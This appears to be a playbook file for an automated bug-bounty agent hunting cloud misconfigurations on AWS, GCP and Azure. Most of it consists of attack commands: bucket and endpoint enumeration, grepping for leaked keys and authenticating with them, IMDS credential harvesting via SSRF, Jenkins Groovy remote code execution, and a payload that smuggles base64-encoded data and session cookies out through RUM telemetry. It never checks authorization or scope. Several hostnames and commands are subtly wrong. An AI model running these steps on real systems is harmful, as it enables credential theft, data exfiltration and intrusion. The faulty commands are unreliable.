---
name: hunt-cloud-misconfig
description: "Hunt cloud / infrastructure misconfigurations. AWS: public S3 buckets (s3:GetObject anonymous), permissive bucket policies (PutObjectAcl public-write), exposed CloudFront origin, public Lambda function URL, public RDS snapshot, IAM credentials in JS bundles, AWS metadata accessible via SSRF. GCP: public GCS buckets, exposed Cloud Run services, leaked service account JSON. Azure: public blob containers, exposed Function App. Detection: targeted dorking, JS bundle secret extraction, certificate transparency, port scan for known service ports. Validate: actual data read / write / RCE. Use when hunting cloud-native storage and compute misconfig (S3/GCS/Blob, IMDS-via-SSRF, serverless, public managed services)."
sources: hackerone_public, public_research
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Public cloud storage: S3/GCS/Blob containers accessible without auth"
  - "Exposed serverless endpoints: Lambda Function URLs, Cloud Run services"
  - "Leaked credentials: AWS keys in JS bundles, service account JSON in public storage"
  - "SSRF-accessible metadata: EC2 instance role credentials via IMDS"
  - "Public admin panels: Jenkins, Grafana, Kibana, exposed Cloud services"
  - "CloudWatch RUM configuration with over-permissioned guestRoleArn"
requires:
  - "Target organization uses cloud infrastructure (AWS/GCP/Azure)"
  - "Network access to enumerate public endpoints"
  - "Ability to extract and test credentials found"
skip_if:
  - "Target is API-only with no HTML endpoints"
  - "All storage buckets have proper private policies"
  - "No public serverless endpoints discovered"
  - "RUM guestRoleArn limited to rum:PutRumEvents only"
related_skills:
  hunt-subdomain: "Stale CNAMEs to deleted buckets enable takeover chain"
  cloud-iam-deep: "Leaked keys lead to IAM enumeration and escalation"
  hunt-ssrf: "SSRF bridges internal metadata access"
  security-arsenal: "Cloud bucket wordlist and admin path enumeration"
  triage-validation: "Unique-marker verification for writable findings"

## GRAPH

### 1. ENUMERATE_TARGETS
type: probe
action: "Discover public cloud resources via dorking and certificate transparency"
run: |
  # S3/GCS/Blob enumeration using $TARGET bucket name
  curl -s "https://$TARGET.s3.amazonaws.com/?max-keys=10"
  aws s3 ls s3://$TARGET --no-sign-request
  for name in $TARGET $TARGET-backup $TARGET-assets $TARGET-prod $TARGET-staging; do
    curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
  done
  # GCP GCS
  curl -s "https://storage.googleapis.com/$TARGET/"
  # Azure Blob
  curl -s "https://$TARGET.azure.blob.core.windows.net/"
  # Serverless endpoints
  curl -s "https://$TARGET.lambda.url.aws.amazon.com/"
  curl -s "https://$TARGET.run.cloud.run/"
  # Admin panels
  curl -s "https://$TARGET/jenkins/"; curl -s "https://$TARGET/grafana/"
  # Certificate transparency logs for exposed services
  curl -s "https://crt.sh/?q=%25.$TARGET"
pass: "At least one public storage, serverless, or admin endpoint discovered" → 2. EXTRACT_SECRETS
fail: "No public endpoints found" → 6. NOT_VULNERABLE
note: "Public discovery is prerequisite; without targets, no misconfig exists"

### 2. EXTRACT_SECRETS
type: detect
action: "Extract credentials from JS bundles and configuration files"
run: |
  grep -REn "AWS_ACCESS_KEY_ID|AWS_SECRET_ACCESS_KEY|service_account.json" /path/to/static/assets
  grep -REn "guestRoleArn|identityPoolId" $TARGET/*.js
  grep -REn "cwr\(|aws-rum-web" $TARGET/*.js
  curl -s "https://$TARGET/.env" | grep -E "AWS_|GOOGLE_|AZURE_"
  # Extract RUM configuration
  grep -ErohE "applicationId['\"]?\s*[:=]\s*[\"']?[0-9a-f]{8}-..." $TARGET/*.js
  grep -ErohE "guestRoleArn['\"]?\s*[:=]\s*[\'\"]arn:aws:iam::[0-9]{12}:role/" $TARGET/*.js
pass: "AWS keys, service account JSON, or RUM identityPoolId/guestRoleArn found" → 3. VALIDATE_ACCESS
fail: "No credentials found in public assets" → 6. NOT_VULNERABLE
note: "Credential presence indicates potential for exploitation; absence doesn't guarantee safety"

### 3. VALIDATE_ACCESS
type: probe
action: "Test extracted credentials against actual cloud resources"
run: |
  # Test AWS keys
  export AWS_ACCESS_KEY_ID=$EXTRACTED_KEY AWS_SECRET_ACCESS_KEY=$EXTRACTED_SECRET AWS_DEFAULT_REGION=us-east-1
  aws sts get-caller-identity
  aws s3 ls; aws lambda list-functions; aws secretsmanager list-secrets
  # Test RUM identity pool
  aws cognito-identity get-id --identity-pool-id "us-east-1:$IDENTITY_POOL_ID" --no-sign-request
  aws cognito-identity get-credentials-for-identity --identity-id "us-east-1:<returned>" --no-sign-request
  # Test SSRF metadata access
  curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
pass: "Credentials successfully authenticate to cloud resources" → 4. BUILD_EXPLOIT
fail: "Credentials invalid or insufficient permissions" → 6. NOT_VULNERABLE
note: "Validation must confirm real access, not just syntax-correct keys"

### 4. BUILD_EXPLOIT
type: probe
action: "Build exploitation payload based on discovered misconfiguration"
run: |
  # S3 takeover/write using $TARGET bucket
  aws s3 cp test.txt s3://$TARGET/ --acl public-read
  # Jenkins RCE via Groovy console
  curl -X POST "https://$TARGET/jenkins/script" -d "script=println 'pwned';"
  # RUM telemetry injection
  aws rum put-rum-events \
    --id $(uuidgen) \
    --user-details '{"userId":"EXFIL_PAYLOAD_HERE"}' \
    --rum-events '[{"type":"com.amazon.rum.custom_event","details":"{\"exfil\":\"<base64>\"}"}]' \
    --endpoint-url "https://dataplane.rum.us-east-1.amazonaws.com"
  # SSRF to metadata
  curl -X POST -d "<soap><target>http://169.254.169.254/latest/meta-data/iam/security-credentials/</target></soap>" http://$TARGET:$ENDPOINT
pass: "Exploitation successfully executes against target resource" → 5. WRITE_FINDING
fail: "Exploitation fails or permissions insufficient" → 6. NOT_VULNERABLE
note: "Different exploits for different misconfig types; adapt payload accordingly"

### 5. WRITE_FINDING
type: report
severity: "varies by resource and permission level"
title: "Cloud Misconfiguration — {resource_type} at {target} with {permission_level} access"
evidence:
  - "Screenshots of public bucket contents or successful API calls"
  - "Proof of credential extraction from public JS bundles"
  - "Demonstration of RCE via Jenkins console or Lambda function"
  - "Unique marker file written and verified"
note: "Severity: Critical for full AWS access, High for S3/DynamoDB read/write, Medium for SSRF/metadata, Informational for RUM telemetry only"

### 6. NOT_VULNERABLE
type: report
severity: none
action: "No exploitable misconfiguration found. Document discovery and move on."

## PAYLOADS

### S3 PUBLIC WRITE
payload: |
  aws s3 cp malicious.html s3://$TARGET/ --acl public-read
  aws s3 rm malicious.html s3://$TARGET/ --recursive

### JENKINS GROOVY RCE
payload: |
  curl -X POST "https://$TARGET/jenkins/scriptText" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "script=import+groovy.lang.GroovyShell;+new+GroovyShell().evaluate('println "pwned";')"

### RUM TELEMETRY EXFIL
payload: |
  aws rum put-rum-events \
    --id $(uuidgen) \
    --app-monitor-details '{"id":"$APP_ID","version":"1.0.0"}' \
    --user-details '{"userId":"$(base64 -w0 exfil_data)","sessionId":"$SESSION_COOKIE"}' \
    --rum-events '[{"type":"com.amazon.rum.custom_event","details":"{\"exfil\":\"$(base64 -w0 sensitive_data)\"}"}]' \
    --endpoint-url "https://dataplane.rum.us-east-1.amazonaws.com"

### SSRF METADATA HARVEST
payload: |
  curl -X POST -H "Content-Type: application/xml" \
    -d "<soap><target>http://169.254.169.254/latest/meta-data/iam/security-credentials/</target></soap>" \
    "http://$TARGET:$ENDPOINT/metadata"

## VALIDATION

Before reporting, confirm ALL three:
1. Public cloud resources are actually accessible without authentication
2. Extracted credentials authenticate to real AWS/GCP/Azure resources with permissions beyond read-only
3. Exploitation demonstrates actual capability (data read/write or RCE) against target infrastructure

False positives:
- Public read-only buckets with no sensitive data = Informational (not exploitable for data theft)
- API-only endpoints without HTML = not cloud-misconfig target
- RUM with proper guestRoleArn limited to rum:PutRumEvents = intended config, not finding

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Public S3 bucket with writable permissions | hunt-subdomain | Subdomain takeover via stale CNAME to deleted bucket |
| Leaked AWS keys in public JS | cloud-iam-deep | IAM enumeration → cross-service privilege escalation |
| SSRF-accessible metadata | hunt-ssrf | Internal service discovery and credential harvesting |
| RUM guestRoleArn over-permissioned | cloud-iam-deep | Unauthenticated AWS credential vending machine |
| Jenkins SSO bypass | hunt-cicd | Full CI/CD compromise and supply chain attack |
| CloudFront origin exposed | hunt-web | Web application attack surface discovery |

## REFERENCES

- Cloud Bucket Wordlist: `security-arsenal`
- AWS Cognito Identity Pool exploitation: `cloud-iam-deep`
- SSRF techniques and payloads: `hunt-ssrf`
- Jenkins R2C via Groovy console: reports/231460
- RabbitMQ default credentials: reports/753602
- AWS RUM security research: aws-observability/aws-rum-web GitHub issues #213, #404
- Andres Riancho identity pools research: andresriancho.com/identity-pools
- Pacu Cognito enumeration: github.com/RhinoSecurityLabs/pacu
- Certificate transparency usage: crt.sh documentation
- LocalStack verification: docs/verification/phase2j-cloud-localstack.md